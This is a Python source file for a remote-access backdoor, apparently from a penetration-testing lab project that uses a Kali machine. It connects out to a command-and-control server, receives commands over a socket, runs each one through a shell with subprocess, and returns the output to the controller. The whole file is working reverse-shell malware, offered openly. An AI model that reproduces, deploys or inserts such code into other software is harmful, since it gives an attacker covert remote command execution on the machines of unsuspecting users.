import json
import os
import socket
import subprocess
import time

import config

# this is the payload/backdoor

C2_SERVER_IP = config.KALI_BOX_IP
C2_SERVER_PORT = config.LISTENER_PORT


def send(data):
    serialized_command = json.dumps(data)
    socket_connection.send(serialized_command.encode('utf-8'))


def receive():
    command_buffer = ''
    while True:
        try:
            command_buffer += socket_connection.recv(1024).decode('utf-8')
            return json.loads(command_buffer)
        except ValueError:
            continue


def server(server_ip, server_port):
    global socket_connection
    socket_connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    while True:
        try:
            socket_connection.settimeout(5)  # Set a timeout for the connection attempt
            socket_connection.connect((server_ip, server_port))
            print("Connected to C2 server")
            break
        except ConnectionRefusedError:
            print(f"Connection refused, retrying in 5 seconds...")
            time.sleep(5)  # Wait and retry


def run():
    while True:
        command = receive()
        process = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE,
                                   stderr=subprocess.PIPE, stdin=subprocess.PIPE,
                                   universal_newlines=True)
        if (process.stdout and process.stderr):
            combined_output = process.stdout.read() + process.stderr.read()
            send(combined_output)


def main():
    print("starting backdoor...")
    server(C2_SERVER_IP, C2_SERVER_PORT)
    run()


if __name__ == '__main__':
    main()
    